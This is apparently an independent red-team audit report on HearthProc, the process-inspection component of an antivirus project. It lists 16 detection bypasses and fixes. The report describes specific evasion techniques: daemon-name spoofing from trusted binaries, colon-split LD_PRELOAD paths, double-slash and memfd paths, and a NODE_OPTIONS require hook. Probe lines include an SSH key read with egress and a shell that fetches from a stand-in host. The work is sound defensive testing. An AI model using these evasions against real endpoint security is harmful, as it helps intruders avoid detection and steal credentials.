# HearthProc v1 — Law 4 Round 1 Independent Red-Team Audit

- **Auditor role:** Independent Read-Only Red-Team Security Auditor (HearthAV Scientific Law 4)
- **Branch:** `research/proc/redteam` (branched from `research/process-inspector-v1` at `f658df2`)
- **Write scope:** `research/process_inspector_v1/redteam/` only (**0** files modified under `HearthAV/`)
- **Execution environment:** Air-gapped Linux KVM guest via `HearthAV/tests/vm/hearthshell_vm_lab/vm_runner.py exec`
- **Artifacts:** [round1_wargame.py](round1_wargame.py), [round1_report.json](round1_report.json)
- **Verdict:** **`REVISE`**

## Executive Summary

| Metric | Value |
| --- | --- |
| Total probes executed | **85** |
| Passed | **39** (45.88%) |
| Failed | **46** (54.12%) |
| Benign twins (`HIGH`/`CRITICAL` FPs) | **6 / 6 passed** (0 FPs) |
| Dev corpus SHA-256 (`proc_inspector_corpus_v1.json`) | `5e9dd3605d9da0ef0fb87e60b85640e27e2e0997a4089bb8c928775dc1e318d8` |
| Dev corpus canonical hash count | 343 |
| Red-team unique probe hash count | 85 |
| **SHA-256 overlap with dev corpus** | **0** (100% disjoint) |

### Root-Cause Severity Distribution

- **CRITICAL:** 3 (`RC-01`, `RC-02`, `RC-03`)
- **HIGH:** 7 (`RC-04`, `RC-05`, `RC-06`, `RC-07`, `RC-08`, `RC-09`, `RC-10`)
- **MEDIUM:** 4 (`RC-11`, `RC-12`, `RC-13`, `RC-14`)
- **LOW / Informational:** 2 (`RC-15`, `RC-16`)

### Controls Verified Strong

- **Cross-view / memory / memfd provenance overrides:** `RT_APT_04`, `RT_APT_05`, `RT_APT_06` all stayed `CRITICAL` even with package metadata present.
- **Benign twins:** `RT_TWIN_01`–`RT_TWIN_06` (`systemctl`, `ls`, `prctl(15, b'tokio-rt-worker')`, `systemd-journald` `io_uring`, `ssh`, packaged `rsync` with `T3` static coincidence) produced **0** `HIGH`/`CRITICAL` false positives.
- **Cache symlink rejection & permissions:** `RT_DOS_01` rejected a symlink-planted `proc_vocab_v1.sqlite` without modifying the target; `RT_DOS_03` tightened a pre-existing `0o644` cache file to `0o600`.
- **Symlink loop immunity:** `RT_DOS_07` scanned a self-referential symlink loop directory in `0.08 ms` and still detected `io_uring`.
- **C11 visual-spoofing neutralization:** `RT_DOS_04` and `RT_UI_02` confirmed that C11 `hs_escape_display` explicitly neutralizes Arabic Letter Mark `U+061C` as `[ALM U+061C]`, alongside CRLF/LS/NEL/BiDi/C1 CSI flattening.
- **Specific `prctl` negative controls:** `RT_MASQ_33` (`CDLL('libc.so.6')`) and `RT_MASQ_34` (assigned `lib` + two `getattr` calls) were both NOT whitelisted and emitted `py_ast_memory_loader`.
- **Underscore flag & partial PEM redaction:** `RT_SEC_01` (`--api_key=...`) and `RT_SEC_06` (single-argv PEM without `END` marker) were fully redacted.

---

## Findings & Root Causes

### `RC-01` — CRITICAL: Daemon masquerade check bypassed from any trusted-prefix binary
- **Location:** `HearthAV/src/monitoring/proc_inspect_rules.py:535-542`
- **Probes:** `RT_MASQ_07_DAEMON_TRUNC15_TRUSTED_EXE`, `RT_MASQ_08_DAEMON_TIMESYN_TRUSTED_EXE`, `RT_MASQ_09_DAEMON_NETMGR_TRUSTED_EXE`
- **Observed:** All 3 returned `codes=[]`, `level="INFO"`, `score=0.0`.
- **Root cause:** `detect_identity_anomalies` evaluates `if spoof_daemon and kthread_flag == 0 and (not _is_trusted_path(exe_path) or _is_untrusted_path(exe_path)):`. Because `/usr/bin/python3` and `/usr/bin/curl` reside in `TRUSTED_SYSTEM_BIN_PREFIXES`, any packaged interpreter or unrelated binary under `/usr/bin/`, `/usr/lib/`, `/usr/local/bin/`, or `/opt/` can rename `comm` to `systemd-resolve`, `systemd-timesyn`, or `NetworkManager` and completely bypass `masquerade.daemon_untrusted_exe_path`.
- **Fix:** Check `exe_base != spoof_daemon and exe_base[:15] != spoof_daemon[:15]` (with canonicalized `exe_path`) in addition to trusted-path verification.

### `RC-02` — CRITICAL: `LD_PRELOAD` and `LD_AUDIT` multi-lib and path-traversal bypass
- **Location:** `HearthAV/src/monitoring/proc_inspect_rules.py:553-566`
- **Probes:** `RT_MASQ_17_LD_PRELOAD_MULTILIB_COLON`, `RT_MASQ_18_LD_PRELOAD_MULTILIB_SPACE`, `RT_MASQ_19_LD_PRELOAD_TRAVERSAL`, `RT_MASQ_22_LD_AUDIT_MULTILIB_COLON`
- **Observed:** All 4 returned `codes=[]`, `level="INFO"`, `score=0.0`.
- **Root cause:** Rules check `not val.startswith(TRUSTED_SYSTEM_BIN_PREFIXES)` on the raw unsplit string. glibc `ld.so` splits `LD_PRELOAD`/`LD_AUDIT` on `:` and whitespace and resolves `..` segments, so prefixing a trusted library path (`/usr/lib/.../libc.so.6:/tmp/rt_hook.so`, space-separated `/tmp/rt_hook.so`, or `/usr/lib/../../tmp/rt_hook.so`) completely evades detection.
- **Fix:** Split `val` on `r"[:\s]+"`, normalize every token with canonical path normalization (collapsing leading `//`), and flag if **any** non-empty entry falls outside `TRUSTED_SYSTEM_BIN_PREFIXES` (or inside `UNTRUSTED_EXEC_PREFIXES`).

### `RC-03` — CRITICAL: `_is_benign_prctl_set_name` spoof-list and unsafe-primitive bypasses
- **Location:** `HearthAV/src/hearthshell/hearthshell_python_ast.py:1135-1163`
- **Probes:** `RT_MASQ_28_PRCTL_SPOOF_DAEMONS`, `RT_MASQ_29_PRCTL_PLUS_STRING_AT`, `RT_MASQ_30_PRCTL_PLUS_OS_POPEN`, `RT_MASQ_31_PRCTL_PLUS_LOADLIBRARY_GETATTR`, `RT_MASQ_32_PRCTL_PLUS_EXEC_COMPILE`
- **Observed:**
  - `RT_MASQ_28`: 6/6 spoof names (`NetworkManager`, `dbus-broker`, `bluetoothd`, `systemd-timesyn`, `watchdog/0`, `btrfs-transacti`) returned `True` (whitelisted).
  - `RT_MASQ_29`: `whitelisted=True`, `ast_threat_evidence=[]` (`ctypes.string_at` silently passed as benign!).
  - `RT_MASQ_31`: `whitelisted=True`, `ast_threat_evidence=[]` (`getattr(ctypes.cdll.LoadLibrary(None), 'memfd' + '_create')` silently passed as benign!).
  - `RT_MASQ_30` & `RT_MASQ_32`: `whitelisted=True` (suppressed `py_ast_memory_loader`, though caught by secondary `py_ast_shell_proxy`/`py_ast_obf_exec`).
- **Root cause:** Uses a narrow regex/substring denylist instead of an AST-level single-statement check. It omits `ctypes.string_at`, `ctypes.cdll.LoadLibrary`, `os.popen`, `exec`, `eval`, `compile`, `__import__`, `getattr`, and fails to share `SYSTEM_DAEMON_NAMES` / `_TRUNC15_DAEMON_PREFIXES` / `_KTHREAD_NAME_RE` from `proc_inspect_rules.py`.
- **Fix:** Parse the AST and allow-list **only** a module consisting exclusively of `import ctypes` and a single `ctypes.CDLL(None).prctl(15|PR_SET_NAME, <literal>, 0, 0, 0)` call whose literal fails the canonical daemon/kthread spoof check.

### `RC-04` — HIGH: `io_uring` allowlist bypassed by spoofing `comm` on packaged interpreters
- **Location:** `HearthAV/src/monitoring/proc_inspect_rules.py:600-608`
- **Probes:** `RT_APT_01_IO_URING_PY_SPOOF_POSTGRES`, `RT_APT_02_IO_URING_CURL_SPOOF_NGINX`
- **Observed:** Both returned `codes=[]`, `level="INFO"`, `score=0.0`.
- **Root cause:** Uses `(comm in KNOWN_BENIGN_IO_URING_NAMES or exe_base in KNOWN_BENIGN_IO_URING_NAMES)`. Because `python3` and `curl` are packaged and under `/usr/bin/`, spoofing `comm` to `postgres` or `nginx` silences `evasion.unexpected_io_uring`.
- **Fix:** Drop `comm` from the exemption check; require `exe_base in KNOWN_BENIGN_IO_URING_NAMES` (and remove generic/test names such as `io_uring_test`).

### `RC-05` — HIGH: `SENSITIVE_CLIENT_EXEMPT` spoofable via `/tmp/ssh` or `comm="ssh"`
- **Location:** `HearthAV/src/monitoring/proc_inspect_rules.py:82-86, 641`
- **Probes:** `RT_APT_08_SENSITIVE_EXEMPT_SPOOF_TMP_SSH`, `RT_APT_09_SENSITIVE_EXEMPT_SPOOF_COMM_SSH`
- **Observed:**
  - `RT_APT_08` (`/tmp/ssh` reading `~/.ssh/id_rsa` with egress): missed `chain.sensitive_read_with_egress` (only `exec.untrusted_path`).
  - `RT_APT_09` (`/usr/bin/python3` with `comm="ssh"` reading `~/.ssh/id_rsa` with egress): `codes=[]`, `level="INFO"`, `score=0.0`.
- **Root cause:** Exemption checks `exe_base not in SENSITIVE_CLIENT_EXEMPT and comm not in SENSITIVE_CLIENT_EXEMPT` with no path, package, or `exe_base == comm` check.
- **Fix:** Exempt only when `exe_base in SENSITIVE_CLIENT_EXEMPT`, `_is_trusted_path(exe_path)` is `True`, and `package` is verified (do not exempt on attacker-controlled `comm`).

### `RC-06` — HIGH: Path-normalization bypasses (`//tmp/`, literal `" (deleted)"` dir, `/memfd:` `.so`)
- **Location:** `HearthAV/src/monitoring/proc_inspect_rules.py:434-452, 488, 577-586`
- **Probes:** `RT_MASQ_11_DOUBLE_LEADING_SLASH_EXE`, `RT_MASQ_12_FAKE_DELETED_DIR_TRAVERSAL`, `RT_MASQ_15_ROGUE_SO_DOUBLE_SLASH`, `RT_MASQ_16_ROGUE_SO_MEMFD`
- **Observed:**
  - `RT_MASQ_11` (`//tmp/rt_dslash`): `codes=[]`, `level="INFO"`.
  - `RT_MASQ_12` (`/usr/bin/python3 (deleted)/../../../tmp/rt_sneaky`): downgraded to `MEDIUM` (`exec.deleted_unlinked_binary`), missed `exec.untrusted_path`.
  - `RT_MASQ_15` (`mapped_libs=["//tmp/rt_rogue.so"]`): `codes=[]`, `level="INFO"`.
  - `RT_MASQ_16` (`mapped_libs=["/memfd:rt_mod.so"]`): `codes=[]`, `level="INFO"`.
- **Root cause:**
  1. POSIX `os.path.normpath("//tmp/x")` preserves two leading slashes (`"//tmp/x"`), failing `startswith("/tmp/")`.
  2. `split(" (deleted)", 1)[0]` truncates mid-path if any parent directory contains `" (deleted)"`, rather than stripping only a trailing suffix (`removesuffix(" (deleted)")`).
  3. Rule #7 checks `UNTRUSTED_EXEC_PREFIXES`, `"/.hidden/"`, `"/.cache/"`, omitting `"/memfd:"` for mapped shared objects.
- **Fix:** Collapse multiple leading slashes (`re.sub(r"^/{2,}", "/", p)`) before `os.path.normpath`, use `removesuffix(" (deleted)")`, and flag `/memfd:` in `mapped_libs`.

### `RC-07` — HIGH: Incomplete `env_hooks` coverage and `NODE_OPTIONS` 64-char truncation
- **Location:** `HearthAV/src/monitoring/proc_inspect_rules.py:350-356, 567-574`
- **Probes:** `RT_MASQ_23_PYSTARTUP_RELATIVE`, `RT_MASQ_24_NODE_OPTIONS_HOME_DOTFILE`, `RT_MASQ_25_LD_LIBRARY_PATH_TMP`, `RT_MASQ_26_GCONV_PATH_TMP`, `RT_MASQ_27_NODE_OPTIONS_TRUNC64`
- **Observed:** `RT_MASQ_23`–`RT_MASQ_26` all returned `codes=[]`, `level="INFO"`. `RT_MASQ_27` kept only `"--max-old-space-size=4096 --openssl-legacy-provider --trace-gc -"`, silently dropping `--require=/tmp/rt_evil.js`.
- **Root cause:** `LD_LIBRARY_PATH` and `GCONV_PATH` are listed in `SENSITIVE_ENV_HOOK_KEYS` but never checked in `detect_identity_anomalies`; interpreter hooks ignore relative paths and home dotfiles outside `/.cache/`; `summarize_environ_keys` regex `(?:--require|-r)\s+(\S+)` misses `--require=<path>` and `--import`, truncating the fallback to `val[:64]`.
- **Fix:** Add rules for `LD_LIBRARY_PATH` and `GCONV_PATH`, flag relative/dotfile interpreter hook targets, and match `(?:--require|--import|-r)(?:=|\s+)(\S+)` before bounding length.

### `RC-08` — HIGH: Quadratic $O(n^2)$ ReDoS in `_URL_CRED_RE`
- **Location:** `HearthAV/src/monitoring/proc_inspect_rules.py:124`
- **Probes:** `RT_DOS_06_HUGE_CMDLINE_BOUNDED` (plus host-side isolation of `_URL_CRED_RE`)
- **Observed:** Redacting a single 64 KiB `--flag=AAAA...` argument took **3,549.9 ms** inside the KVM guest (isolated `_URL_CRED_RE.sub()` took **5,037.6 ms** on 65,536 bytes).
- **Root cause:** Unbounded `[a-zA-Z][a-zA-Z0-9+.-]*://` backtracks quadratically across long alphanumeric runs without `://`. Ten processes with 64 KiB args would stall `snapshot_tree()` for >35 seconds.
- **Fix:** Short-circuit with `if "://" in item:` before applying `_URL_CRED_RE`, and bound the scheme quantifier (`[a-zA-Z][a-zA-Z0-9+.-]{0,15}://`).

### `RC-09` — HIGH: Secret leakage across `redact_cmdline` and `summarize_environ_keys`
- **Location:** `HearthAV/src/monitoring/proc_inspect_rules.py:111-130, 311-361`
- **Probes:** `RT_SEC_02`, `RT_SEC_03`, `RT_SEC_04`, `RT_SEC_05`, `RT_SEC_07`, `RT_SEC_08` (6/8 secret probes leaked)
- **Observed leaks:**
  - `RT_SEC_02`: `mysql -u app -pMOCK_RT_MYSQLPW_2222` (short attached `-p`)
  - `RT_SEC_03`: `Authorization: Token MOCK_RT_AUTHTOK_3333`
  - `RT_SEC_04`: `AWS_ACCESS_KEY_ID=MOCK_RT_AWSID_4444`, `GH_TOKEN=MOCK_RT_GHTOK_5555`, `PRIVATE_KEY=MOCK_RT_PRIV_6666`
  - `RT_SEC_05`: `{"api_key":"MOCK_RT_JSONKEY_7777","password":"MOCK_RT_JSONPW_8888"}`
  - `RT_SEC_07`: `--db-password=MOCK_RT_DBPW_1212` and `Authorization: Basic dXNlcjpNT0NLUlcxMzEz`
  - `RT_SEC_08`: `hook_targets["LD_PRELOAD"] = "/tmp/hook.so?token=MOCK_RT_LD_SEC_5252"` (also flows unredacted into `ThreatFinding.evidence`).
- **Root cause:** `_ARG_SECRET_FLAG_RE` lacks prefix wildcards and short `-p<val>` handling; no redactors exist for `Token`/`Basic`/`ApiKey` auth headers, `KEY=VAL` env-style argv entries, or JSON key/value secrets; `summarize_environ_keys` stores `LD_PRELOAD`/`NODE_OPTIONS`/etc. values without passing them through secret redaction.
- **Fix:** Add targeted redactors for `-p<non-empty>`, prefixed `--*-(token|password|passwd|secret|key)=`, `Authorization: (Bearer|Token|Basic|ApiKey) `, `(?i)\b(AWS_ACCESS_KEY_ID|GH_TOKEN|GITHUB_TOKEN|PRIVATE_KEY|SECRET|API_KEY)=...`, JSON sensitive fields, and run `hook_targets` values through the redactor.

### `RC-10` — HIGH: Gzip-bomb amplification and unbounded reads in `_parse_manpage_index`
- **Location:** `HearthAV/src/monitoring/proc_inspect_vocab.py:287-293`
- **Probes:** `RT_DOS_05_MANPAGE_GZIP_FULL_DECOMP`
- **Observed:** Source inspection confirmed `raw = f.read_bytes()` executes before `if len(raw) > 256 * 1024`, and `gzip.decompress(raw)[:8192]` expands the entire gzip stream into memory before slicing (a 1,052-byte benign synthetic fixture expands to 1,048,576 bytes, ~997×). Also omits `O_NOFOLLOW` and `S_ISREG` checks.
- **Fix:** Open via `O_NOFOLLOW` + `fstat` (`S_ISREG` + `st_size <= 256 * 1024`), then stream-read `gzip.GzipFile(fileobj=...).read(8192)`.

### `RC-11` — MEDIUM: Inline LOTL payload and combined-flag parsing bypasses
- **Location:** `HearthAV/src/monitoring/proc_inspect_rules.py:622-637`, `HearthAV/src/monitoring/proc_inspect.py:310`
- **Probes:** `RT_APT_13`, `RT_APT_14`, `RT_APT_15`, `RT_APT_16`, `RT_APT_21`, `RT_APT_22`, `RT_APT_23`
- **Observed:** All 7 returned `codes=[]`, `level="INFO"`, `score=0.0`.
- **Root cause:** Pipe-to-shell regex omits `zsh`, `fish`, `ksh`, `ash`, absolute paths (`/bin/sh`), and command substitution (`eval $(curl ...)`); flag checks match only literal `"-c"`, `"-e"`, `"-r"` tokens, missing `-ec`, `-uc`, `-pe`, and `--eval=`.
- **Fix:** Parse combined short flags and `--eval=`, expand target shell alternation to include optional path prefixes and `zsh|ksh|fish|ash|perl|node|ruby`, and detect `eval`/`source` with `curl`/`wget` command substitution.

### `RC-12` — MEDIUM: Kernel-thread regex misses leading space & Linux 6.x `kdmflush/`/`kcryptd/` suffixes
- **Location:** `HearthAV/src/monitoring/proc_inspect_rules.py:94-103, 506`
- **Probes:** `RT_MASQ_01_KTHREAD_LEADING_SPACE`, `RT_MASQ_05_KTHREAD_KDMFLUSH_DEV`, `RT_MASQ_06_KTHREAD_KCRYPTD_DEV`
- **Observed:** All 3 returned `codes=[]`, `level="INFO"`, `score=0.0` (while `ksoftirqd/9`, `watchdog/0`, and `btrfs-transacti` were properly flagged `CRITICAL`).
- **Root cause:** Line 506 does not `.strip()` `comm` (inconsistent with `explain_kthread`); `_KTHREAD_NAME_RE` anchors `kdmflush$` and `kcryptd$` with `$`, missing device-suffixed names (`kdmflush/254:0`, `kcryptd/253:0`).
- **Fix:** Strip `comm` before matching and allow optional `/...` suffix on `kdmflush` and `kcryptd`.

### `RC-13` — MEDIUM: `realize_process_explanation` masks `CRITICAL` findings with `findings[0]`
- **Location:** `HearthAV/src/monitoring/proc_inspect_rules.py:772, 800`
- **Probes:** `RT_APT_26_EXPLANATION_SEVERITY_MASKING`
- **Observed:** Process carrying both `exec.deleted_unlinked_binary` (`MEDIUM`) and `inject.untrusted_so_mapped` (`CRITICAL`) received verdict `CRITICAL`, yet `summary` and `why_flagged` described only the removed binary (`"app was removed while running"`) and hid the rogue injected `.so`.
- **Root cause:** Uses `findings[0]` directly instead of selecting the highest-severity finding (unlike `calibrate_risk_verdict` at line 715).
- **Fix:** Select `top = max(findings, key=lambda f: _SEV_WEIGHTS.get(f.severity, 0.0))` in `realize_process_explanation`.

### `RC-14` — MEDIUM: Corrupt SQLite cache fails to self-heal; TOCTOU & journal symlink risk
- **Location:** `HearthAV/src/monitoring/proc_inspect_vocab.py:141-163, 470-500`
- **Probes:** `RT_DOS_02_CORRUPT_CACHE_RECOVERY`
- **Observed:** Both the first and second `warm_or_build()` calls returned `"cold_built"`.
- **Root cause:** `_save_cache` swallows `sqlite3.Error` without replacing a corrupt cache file, permanently degrading startup to slow cold builds. Additionally, `_open_cache_nofollow` closes `fd` (line 158) before calling `sqlite3.connect(str(cache_path))`, creating a path-reopen TOCTOU race and allowing `<cache>-journal` symlink attacks under `PRAGMA journal_mode=DELETE`.
- **Fix:** Build into a `0600` temp file in the same `0700` directory (`O_CREAT | O_EXCL | O_NOFOLLOW`) and atomically `os.replace()` into place; unlink corrupt cache files on `DatabaseError`.

### `RC-15` — LOW: XML entity truncation split & unsanitized UI boundary interpolations
- **Location:** `HearthAV/src/monitoring/proc_inspect_rules.py:306-307`; `HearthAV/src/desktop_ui/desktop_processes.py:159-166, 212, 235, 268, 281, 283`
- **Probes:** `RT_UI_03_RISK_MARKUP_ESCAPING`, `RT_UI_04_DESKTOP_UI_STATIC_AUDIT`
- **Observed:**
  - `RT_UI_03` demonstrated that truncating after XML escaping cuts `&lt;` mid-entity into `&l…`:
    `<span foreground='#94a3b8'><b>INFO&#39;&gt;&l…</b></span>` — invalid Pango markup on `markup=2`!
  - `RT_UI_04` flagged unsanitized interpolations of `expl.epistemic_tier` (L212, L235), `pkg` / `node.mem_mode` (L281), and `codes` (L283), plus `sp.cwd` (L268, sanitized upstream in Pass 1 but not re-sanitized at the UI boundary). These use `text=`/`set_text()` (so no Pango XML injection), but unescaped newlines/BiDi in synthetic or future callers could forge rows in Zoom-1/Zoom-2 labels.
- **Fix:** Truncate *before* XML escaping (or trim any incomplete trailing `&[^;\s]*` before appending `…`) and pass `pkg`, `node.mem_mode`, `expl.epistemic_tier`, `f.code`, and `sp.cwd` through `sanitize_single_line()` at the GTK boundary.

### `RC-16` — LOW / Informational: `sshd` absent from `_PARENT_SHELL_ANOMALY_PARENTS`
- **Location:** `HearthAV/src/monitoring/proc_inspect_rules.py:188-192, 655`
- **Probes:** `RT_APT_19_DAEMON_SPAWNS_SHELL_SSHD`
- **Observed:** `sshd` spawning non-interactive `bash -c "curl https://rt.example/s"` with egress returned `codes=[]`, `level="INFO"` (`nginx` and `postgres` correctly triggered `CRITICAL`).
- **Note:** Because `sshd` legitimately spawns interactive user shells, adding it unconditionally would cause false positives. If covered, gate it specifically on non-interactive download/exec flags or unexpected child binaries.

---

## Verdict: **`REVISE`**

HearthProc v1 demonstrates strong architectural foundations (zero background polling, solid benign-twin calibration, intact `mem.*` provenance overrides, symlink-safe cache rejection, `0600` chmod enforcement, and C11 `U+061C` BiDi neutralization). However, **3 `CRITICAL`** and **7 `HIGH`** verified defects—most urgently trusted-path daemon masquerade (`RC-01`), multi-lib `LD_PRELOAD`/`LD_AUDIT` bypass (`RC-02`), `_is_benign_prctl_set_name` allowlist bypass (`RC-03`), `io_uring`/`SENSITIVE_CLIENT_EXEMPT` spoofing (`RC-04`/`RC-05`), path-norm bypasses (`RC-06`), 5 s ReDoS in `_URL_CRED_RE` (`RC-08`), 6/8 secret-redaction leaks (`RC-09`), and manpage gzip-bomb amplification (`RC-10`)—require remediation before graduation or promotion.
